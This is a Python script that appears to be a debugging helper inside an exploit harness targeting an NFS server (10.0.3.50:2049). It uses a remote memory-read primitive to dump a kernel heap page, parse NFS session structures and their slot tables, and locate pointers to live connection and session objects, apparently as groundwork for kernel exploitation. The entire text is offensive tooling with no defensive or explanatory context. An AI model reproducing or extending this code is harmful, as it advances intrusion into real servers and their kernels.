import sys,os,struct,json
sys.argv=["x","10.0.3.50","2049","probe"]
os.environ["TF_KC"]="1"; os.environ["TF_LIVE_JSONL"]="/tmp/dbg7.jsonl"
import tf2_s1_harness as H
KCX=H.KCX
mem=KCX.read(int(os.environ["PG"],0),0x1000)
def q(o): return struct.unpack_from("<Q",mem,o)[0]
print("page",os.environ["PG"],"inuse/obj",KCX.page(int(os.environ["PG"],0)))
# sessions found in this page: sid at +0x38 mod 0x200
for o in range(0,0x1000,0x200):
    sid=mem[o+0x38:o+0x48]
    if sid.strip(b"\0"):
        sls=[q(o+0xb0+8*j) for j in range(42)] if o+0xb0+8*42<=0x1000 else []
        nxt,prv=q(o+0x98),q(o+0xa0)
        print("sess@+%#04x sid=%s next=%#x prev=%#x selfpair=%s slots0=%#x npg=%d"%(o,sid.hex(),nxt,prv,nxt==prv==int(os.environ["PG"],0)+o+0x98,sls[0] if sls else 0,len({x&~0xfff for x in sls if x})))
print("--- qwords pointing at live conns")
for o in range(0,0x1000-8,8):
    w=q(o)
    if H.C2.canon(w):
        try: raw=KCX.read(w,0x40)
        except Exception: continue
        c=H.C2.is_conn(raw,0)
        if c: print("  +%#04x -> conn %#x xp=%#x ses=%#x pers_ok=%s"%(o,w,c["xp"],c["ses"],c["pers_ok"]))
print("--- qwords pointing at a session (se_slots pattern)")
for o in range(0,0x1000-8,8):
    w=q(o)
    if H.C2.canon(w) and w%8==0:
        try: raw=KCX.read(w,0x200)
        except Exception: continue
        if raw[0x38:0x48].strip(b"\0") and all(H.KCX.canon(struct.unpack_from("<Q",raw,0xb0+8*j)[0]) for j in range(42)):
            print("  +%#04x -> session %#x sid=%s"%(o,w,raw[0x38:0x48].hex()[:16]))
